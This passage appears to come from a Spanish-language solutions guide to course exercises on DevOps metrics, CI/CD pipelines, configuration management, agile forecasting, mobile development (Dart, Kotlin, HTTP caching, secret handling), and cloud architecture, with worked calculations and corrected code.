    * *Mediana:* $\frac{4 + 5}{2} = \mathbf{4.5\text{ horas}}$. Conviene reportar la **mediana** porque los dos valores extremos ($26\text{ h}$ y $30\text{ h}$) sesgan el promedio hacia arriba.
  * **Tasa de fallas de cambios (CFR):** $\frac{3\text{ despliegues fallidos (núm. 2, 6 y 10)}}{10\text{ totales}} = \mathbf{30\%}$.
  * **Tiempo medio de restauración (MTTR):** $\frac{40 + 120 + 20}{3} = \frac{180}{3} = \mathbf{60\text{ minutos}}$ ($1\text{ hora}$).

* **(b) Diagnóstico de lotes grandes:**
  En la bitácora los dos cambios con tiempos de entrega más largos son el despliegue `#4` ($26\text{ h}$, OK) y el `#10` ($30\text{ h}$, Falla), lo que refleja que trabajar con lotes grandes esporádicos eleva la variabilidad y el riesgo de introducir defectos. La práctica concreta recomendada es **desarrollo basado en tronco (*trunk-based development*)** con *commits* e integraciones pequeñas y frecuentes.

* **(c) Métrica más débil y mejora:**
  La métrica más débil es la **tasa de fallas de cambios ($30\%$)**, el doble del umbral saludable de DORA ($\le 15\%$). Se mejora agregando pruebas automatizadas de integración y *smoke tests* con despliegue canario/progresivo que aborte automáticamente ante errores.

### Ejercicio 4.2. Revisión de un pipeline de GitHub Actions

* **Cinco problemas detectados:**
  1. *Exposición de secretos en bitácora (lín. 8):* Hacer `echo` del token puede filtrar credenciales en los logs.
  2. *Credenciales en argumentos CLI (lín. 9):* Usar `docker login -p` expone la contraseña en la tabla de procesos; debe pasarse por `--password-stdin`.
  3. *Orden incorrecto de etapas (lín. 10–12):* Construye, publica y despliega a producción antes de correr las pruebas unitarias.
  4. *Silenciamiento de fallas en pruebas (lín. 12):* `pytest || true` fuerza código de salida `0` aunque las pruebas fallen.
  5. *Imagen con etiqueta mutable `:latest` (lín. 7, 10, 11):* Impide trazabilidad e inmutabilidad; debe etiquetarse con `${{ github.sha }}`.

* **Pipeline corregido:**

```yaml
on: [push]
jobs:
  build-test-deploy:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
      - name: Ejecutar pruebas
        run: pytest
      - name: Login seguro en el registro
        run: echo "${{ secrets.REGISTRY_TOKEN }}" | docker login registro.mx -u ci --password-stdin
      - name: Construir y publicar imagen inmutable
        run: |
          docker build -t registro.mx/api:${{ github.sha }} .
          docker push registro.mx/api:${{ github.sha }}
      - name: Desplegar en Kubernetes
        run: kubectl set image deploy/api api=registro.mx/api:${{ github.sha }}
```

### Ejercicio 4.3. Ruta crítica de un pipeline

* **(a) Duración secuencial frente a ejecución paralela:**
  * *Duración secuencial:* $0.5 + 1 + 6 + 4 + 8 + 3 + 1 + 2 + 2 = \mathbf{27.5\text{ minutos}}$.
  * *Con máximo paralelismo:* Tras *checkout* ($0.5$), corren en paralelo tres ramas: (1) *lint* $= 1\text{ min}$; (2) *unitarias* $= 6\text{ min}$; (3) *construir imagen* ($4$) + $\max(\text{integración } 8,\ \text{escaneo } 3) = 12\text{ min}$. Luego siguen en serie: *publicar* ($1$) + *desplegar a staging* ($2$) + *smoke tests* ($2$) $= 5\text{ min}$.
  * *Ruta crítica y duración paralela:*
    `checkout` ($0.5$) $\to$ `construir imagen` ($4$) $\to$ `pruebas de integración` ($8$) $\to$ `publicar imagen` ($1$) $\to$ `desplegar a staging` ($2$) $\to$ `smoke tests` ($2$) $= \mathbf{17.5\text{ minutos}}$.

* **(b) Prioridad de optimización:**
  Conviene optimizar primero las **pruebas de integración ($8\text{ min}$)** o la **construcción de imagen ($4\text{ min}$)** porque pertenecen a la ruta crítica. Reducir las pruebas unitarias a la mitad (de $6$ a $3\text{ min}$) no acorta el pipeline, pues corren en paralelo con la rama de construcción + integración que tarda $12\text{ minutos}$.

### Ejercicio 4.4. Idempotencia en gestión de configuración

* **(a) Problema de `>>` y definición de idempotencia:**
  Si se ejecuta $10$ veces, el operador `>>` agregará $10$ líneas repetidas `vm.max_map_count=262144` al final de `/etc/sysctl.conf` (además de no aplicar el cambio en caliente en el kernel). La **idempotencia** es la propiedad por la cual aplicar una configuración una o múltiples veces produce exactamente el mismo estado del sistema sin efectos secundarios acumulativos, lo cual es indispensable en IaC para re-ejecutar *playbooks* de forma segura (Grubor, Cap. 8).

* **(b) Tarea reescrita de forma idempotente usando Ansible:**

```yaml
- name: Ajustar memoria virtual para la BD
  ansible.posix.sysctl:
    name: vm.max_map_count
    value: '262144'
    state: present
    reload: true
```

* **(c) Dependencia circular (*chicken-and-egg*) en CI/CD:**
  Grubor (Cap. 8) explica que si el servidor de CI/CD (ej. Jenkins) corre como un servicio dentro del propio clúster y es el encargado de desplegar la infraestructura, en el primer despliegue desde cero el clúster aún no existe para alojar al servidor de CI. Se resuelve ejecutando el *bootstrapping* inicial desde una máquina externa (estación de un ingeniero o nodo semilla temporal) y, una vez levantado el clúster, el propio servidor de CI dentro del clúster toma el control.

### Ejercicio 4.5. Pronóstico ágil y ley de Little en Kanban

* **(a) Pronóstico de sprints** (velocidades históricas $[18, 21, 27, 34]$, promedio $= \frac{100}{4} = 25\text{ puntos/sprint}$):
  * *Escenario optimista ($34\text{ pts}$):* $\lceil 160 / 34 \rceil = \mathbf{5\text{ sprints}}$ ($4.71$).
  * *Escenario promedio ($25\text{ pts}$):* $\lceil 160 / 25 \rceil = \mathbf{7\text{ sprints}}$ ($6.40$).
  * *Escenario conservador ($18\text{ pts}$):* $\lceil 160 / 18 \rceil = \mathbf{9\text{ sprints}}$ ($8.89$).
  * *Pronóstico:* Entre $5$ y $9\text{ sprints}$ (alrededor de $6$ a $7\text{ sprints}$ en promedio). Dar un solo número es engañoso porque oculta la variabilidad natural entre sprints y crea una falsa certeza de fecha fija.

* **(b) Ley de Little en Kanban ($\text{WIP} = \lambda \times W$):**
  * Tiempo de ciclo promedio actual: $W = \frac{\text{WIP}}{\lambda} = \frac{12\text{ tarjetas}}{3\text{ tarjetas/día}} = \mathbf{4\text{ días}}$.
  * Límite de WIP necesario para bajar el tiempo de ciclo a $W = 2\text{ días}$: $\text{WIP} = 3\text{ tarjetas/día} \times 2\text{ días} = \mathbf{6\text{ tarjetas}}$.

---

## 5. Desarrollo para Móviles

### Ejercicio 5.1. El *event loop* de Dart

* **Salida exacta del programa:** `A`, `C`, `D`, `B`, `E` (impresos uno por línea).
* **Justificación paso a paso:**
  1. `print('A')` se ejecuta de forma síncrona inmediata al iniciar `main()` $\to$ imprime **`A`**.
  2. `Future(() => print('B'))` agenda el *callback* de `'B'` en la cola de eventos (*Event Queue*).
  3. `scheduleMicrotask(() => print('C'))` agenda `'C'` en la cola de microtareas (*Microtask Queue*).
  4. `Future.value().then((_) => print('D'))` se resuelve sobre un futuro ya completado, por lo que su `.then()` se encola en la cola de microtareas detrás de `'C'`.
  5. `await Future.delayed(Duration.zero)` agenda un evento en la cola de eventos (detrás de `'B'`) y suspende la función `main()`, cediendo el control al *Event Loop*.
  6. El *Event Loop* procesa siempre toda la cola de microtareas antes de tomar el siguiente evento: ejecuta primero **`C`** y luego **`D`**.
  7. Con la cola de microtareas vacía, el *Event Loop* toma el primer elemento de la cola de eventos $\to$ imprime **`B`**.
  8. Toma el siguiente evento de la cola de eventos (el `Future.delayed`), reanudando `main()` después del `await` $\to$ imprime **`E`**.

![Evidencia Ejercicio 5.1 — Ejecución comprobada del Event Loop de Dart](docs/img/guia/ej5_1_dart_event_loop.png)

### Ejercicio 5.2. Bloqueo del hilo principal en Android

* **(a) Consecuencias en UI:**
  En un `targetSdk` moderno (Android 3.0+), hacer una petición de red en el hilo principal lanza de inmediato la excepción `android.os.NetworkOnMainThreadException` y cierra la aplicación. Si se desactiva esa protección (`StrictMode`) y la red tarda $8\text{ s}$, el hilo de UI queda congelado sin procesar eventos táctiles ni dibujar fotogramas; al pasar de $5\text{ s}$, el sistema operativo muestra el diálogo **ANR** (*Application Not Responding*).

* **(b) Código reescrito con corrutinas de Kotlin en un `ViewModel` (`Dispatchers.IO`):**

```kotlin
class LibrosViewModel : ViewModel() {
    var estadoUi by mutableStateOf<UiState>(UiState.Idle)
        private set

    fun cargarLibros() {
        viewModelScope.launch {
            estadoUi = UiState.Cargando
            try {
                val libros = withContext(Dispatchers.IO) {
                    val json = URL("https://api.biblio.mx/libros/").readText()
                    parsear(json)
                }
                estadoUi = UiState.Exito(libros)
            } catch (e: IOException) {
                estadoUi = UiState.Error("No fue posible conectar al servidor")
            }
        }
    }
}
```

* **(c) Comportamiento ante rotación de pantalla:**
  Al rotar la pantalla, Android destruye y recrea la `Activity`. En la versión original, el *listener* retiene una referencia a la `Activity` destruida (provocando una fuga de memoria) y los datos se pierden o fallan al actualizar una vista muerta. En la versión con `ViewModel` (inciso b), el `ViewModel` sobrevive a la rotación de pantalla, la corrutina en `viewModelScope` continúa sin reiniciarse y la nueva `Activity` recibe el estado actualizado.

### Ejercicio 5.3. Reintentos con retroceso exponencial

* **(a) Fórmula de espera** ($\min(c,\ b \cdot 2^k)$ para $k = 0, 1, 2, 3, 4$ con $b = 0.2\text{ s}$):
  * Con $c = 5\text{ s}$: las esperas son $0.2, 0.4, 0.8, 1.6\text{ y } 3.2\text{ s}$. Espera total en el peor caso $= 0.2 + 0.4 + 0.8 + 1.6 + 3.2 = \mathbf{6.2\text{ segundos}}$.
  * Con $c = 1\text{ s}$: las esperas para $k = 3$ y $k = 4$ se topan en $1.0\text{ s} \to [0.2, 0.4, 0.8, 1.0, 1.0]\text{ s}$. La suma baja a **$\mathbf{3.4\text{ segundos}}$**.

* **(b) *Full jitter* y problema de estampida (*thundering herd*):**
  Con *full jitter* cada espera es una variable uniforme en $[0, \text{espera}_k]$, cuya media es la mitad del máximo ($E[U(0, M)] = M/2$):

$$
\text{Espera total esperada} = \frac{6.2\text{ s}}{2} = \mathbf{3.1\text{ segundos}}
$$

El *jitter* evita la estampida (*thundering herd*): sin *jitter*, las $10{,}000$ apps reintentarían exactamente al mismo milisegundo ($0.2\text{ s}$, $0.6\text{ s}$, $1.4\text{ s}$...), tumbando de nuevo al servidor al recuperarse.

* **(c) Métodos HTTP seguros para reintentar:**
  No deben reintentarse automáticamente las peticiones no idempotentes, especialmente `POST` (como confirmar un pago o crear un pedido), porque si el primer intento sí llegó al servidor pero la respuesta se perdió en la red, el reintento duplicará el cobro o el registro. Solo deben reintentarse métodos idempotentes (`GET`, `HEAD`, `PUT`, `DELETE`) o peticiones `POST` que incluyan una llave de idempotencia (`Idempotency-Key`).

### Ejercicio 5.4. Caché HTTP y consumo de datos

* **(a) Cálculo de ahorro con `ETag`:**
  * *Sin `ETag`:* $20\text{ aperturas/día} \times 400\text{ KB} = \mathbf{8{,}000\text{ KB/día}}$ ($8\text{ MB/día}$).
  * *Con `ETag` (partiendo de caché vigente):* Las $2$ veces que cambia el catálogo descargan `200 OK` ($2 \times 400\text{ KB} = 800\text{ KB}$) y las $18$ aperturas restantes devuelven `304 Not Modified` ($18 \times 0.5\text{ KB} = 9\text{ KB}$). Consumo total $= \mathbf{809\text{ KB/día}}$ (ahorro del **$89.89\%$**).
  * *Con `ETag` (peor caso, si la primera apertura del día inicia con caché fría):* $3 \times 400\text{ KB} + 17 \times 0.5\text{ KB} = \mathbf{1{,}208.5\text{ KB/día}}$ (ahorro del **$84.89\%$**).

* **(b) Estrategia *offline-first*:**
  Se guarda localmente en SQLite/Hive el catálogo de libros junto con su `ETag` y fecha de última sincronización. Sin red, la app muestra el catálogo local e indica *"Modo sin conexión (actualizado hace X h)"*. Si el usuario solicita un préstamo sin red, la solicitud se guarda en una cola local como *"Pendiente de confirmación"*; al recuperar la red, se envía al servidor y, si otro usuario ganó el último ejemplar (`409 Conflict`), se notifica al usuario que el libro ya no está disponible.

### Ejercicio 5.5. Secretos en aplicaciones móviles

* **Por qué puede extraerse `sk_live_...`:**
  La bandera `--obfuscate` de Flutter solo renombra identificadores de clases y funciones, pero las cadenas literales como `"sk_live_..."` quedan almacenadas en el binario compilado (`libapp.so`) o pueden interceptarse en memoria al momento de armar la petición HTTP mediante ingeniería inversa (`strings`, `jadx`, `Frida`).
* **Arquitectura correcta:**
  La llave privada `sk_live_...` jamás debe salir del backend. La app móvil se autentica contra el backend propio usando el token de sesión del usuario; el backend valida la operación, llama a la API de pagos con su llave secreta resguardada en un gestor de secretos y devuelve únicamente un token efímero de pago (`client_secret`) a la app.

---

## 6. Problemas Integradores

### Ejercicio 6.1. Monitoreo de invernaderos de extremo a extremo

* **(a) Arquitectura propuesta (servicios administrados y *serverless*):**
  Dado que el equipo es de $3$ personas sin experiencia en operación de servidores y con presupuesto bajo:
  * *Ingesta y alertas (FaaS + Servicios administrados):* Los sensores publican por MQTT a un *broker* administrado (AWS IoT Core / Cloud Pub/Sub). Una función FaaS evalúa cada lectura al vuelo: si $T > 35\,^\circ\text{C}$, envía una notificación *push* inmediata mediante Firebase Cloud Messaging (FCM) en menos de $5\text{ segundos}$ (cumpliendo holgadamente los $< 60\text{ s}$).
  * *Almacenamiento histórico:* Datos recientes en una base de datos de series de tiempo o NoSQL administrada para consultas rápidas de gráficas, con exportación automática de datos antiguos a almacenamiento de objetos frío (S3/GCS) para cumplir los $2\text{ años}$ de histórico a centavos por GB.
  * *API para la app Flutter:* Una API en FastAPI desplegada en un PaaS sin servidor (Cloud Run) o funciones HTTP que escala a cero cuando el encargado no está viendo la app.

* **(b) Estimación de tráfico y volumen:**
  * Total de sensores: $40\text{ invernaderos} \times 25\text{ sensores} = \mathbf{1{,}000\text{ sensores}}$.
  * Tasa de mensajes: $\frac{1{,}000\text{ sensores}}{30\text{ s}} = \mathbf{33.33\text{ mensajes/segundo}}$ ($2{,}000\text{ msg/min}$).
  * Volumen diario: $\frac{1{,}000}{30}\text{ msg/s} \times 86{,}400\text{ s} \times 150\text{ B} = 432{,}000{,}000\text{ B} = \mathbf{432\text{ MB/día}}$.
  * Volumen anual: $432\text{ MB/día} \times 365 = 157{,}680\text{ MB} = \mathbf{157.68\text{ GB/año}}$ ($\mathbf{315.36\text{ GB}}$ para los $2\text{ años}$ de histórico).

* **(c) Pipeline CI/CD y despliegue sin interrupción:**
  En GitHub Actions: al hacer `push` a `main` se ejecutan *linters*, pruebas unitarias (`pytest` y `flutter test`), construcción multietapa de la imagen de la API, escaneo de vulnerabilidades y despliegue automático con revisiones *Blue-Green* / *Rolling Update* con `readinessProbe` para garantizar cero tiempo de inactividad (Grubor, Cap. 7 y 8).

* **(d) Dos riesgos principales y su mitigación:**
  1. *Pérdida de internet en la zona rural que impida enviar una alerta crítica de temperatura:* se mitiga con un pequeño *gateway* local en el invernadero que active una alarma sonora local y guarde lecturas en *buffer* hasta recuperar red.
  2. *Crecimiento de costos o abuso de lecturas en la base de datos:* se mitiga con agregación por hora para gráficas históricas y política de ciclo de vida automático a almacenamiento frío.

### Ejercicio 6.2. De Docker Compose a producción

* **(a) Diferencias en seis dimensiones:**
  1. **Persistencia:** En Compose la base de datos suele usar un montaje local en el disco de la laptop; en producción se requiere almacenamiento persistente desacoplado con redundancia (volúmenes en red EBS/CSI o PostgreSQL administrado) y cuidado de `UID`/`GID` (Grubor, Cap. 5).
  2. **Secretos:** En Compose suelen pasarse en un archivo `.env` o en texto plano; en producción deben inyectarse mediante gestores de secretos cifrados en reposo y tránsito (Docker Secrets, Kubernetes Secrets o KMS).
  3. **Observabilidad:** En la laptop basta con `docker compose logs`; en producción se necesita recolección centralizada de logs, métricas de recursos/latencia (Prometheus/Grafana) y alertas automáticas.
  4. **Respaldos:** En Compose no hay respaldos automáticos; en producción son indispensables *snapshots* automatizados diarios, retención fuera del nodo y pruebas periódicas de restauración.
  5. **Escalamiento y alta disponibilidad:** Compose corre en un solo anfitrión (punto único de falla); producción exige múltiples réplicas de la API con balanceo de carga, límites de memoria/CPU (`--memory`, `--cpus`) y sondas de salud.
  6. **Seguridad de red y contenedores:** En desarrollo los contenedores suelen correr como `root` y exponer el puerto de la BD al host; en producción la BD debe vivir en una red interna aislada, con TLS en Nginx, usuario sin privilegios, `--read-only` y `--cap-drop ALL` (Grubor, Cap. 6).

* **(b) Elección de plataforma según los criterios de Grubor (Cap. 9):**
  Para $2{,}000\text{ usuarios}$ se recomienda un **PaaS de contenedores administrado** (como AWS App Runner / ECS Fargate o Google Cloud Run con BD administrada) o, si se administra en VMs propias, **Docker Swarm** sobre un clúster pequeño:
  * *Necesidades técnicas:* $2{,}000\text{ usuarios}$ representan una carga pequeña/moderada que no justifica la sobrecarga operativa ni el costo de *control plane* de Kubernetes.
  * *Popularidad y ecosistema:* Los PaaS de contenedores y Docker utilizan imágenes OCI estándar, por lo que no hay bloqueo tecnológico si el sistema crece después.
  * *Competencia técnica del equipo:* Grubor enfatiza que adoptar un orquestador complejo sin un equipo de operaciones dedicado introduce más fallas de las que resuelve.

* **(c) Migración de esquema sin interrupción (*Expand and Contract*):**
  Agregar directamente una columna `NOT NULL` sin valor por defecto rompería las réplicas viejas de la API que siguen insertando filas durante el *rolling update*. Se ejecuta en cuatro pasos compatibles hacia atrás:
  1. **Expandir:** Ejecutar `ALTER TABLE ... ADD COLUMN nueva_col TIPO NULL;` (permitiendo nulos o con un `DEFAULT`).
  2. **Actualizar código (etapa *Turquoise*):** Desplegar progresivamente la nueva versión de la API para que empiece a escribir en `nueva_col`, mientras sigue tolerando lecturas con valores nulos.
  3. **Rellenar (*Backfill*):** Ejecutar un lote que actualice las filas históricas donde `nueva_col IS NULL`.
  4. **Contraer:** Cuando todas las réplicas corren la versión nueva y no quedan nulos, aplicar `ALTER TABLE ... ALTER COLUMN nueva_col SET NOT NULL;`.
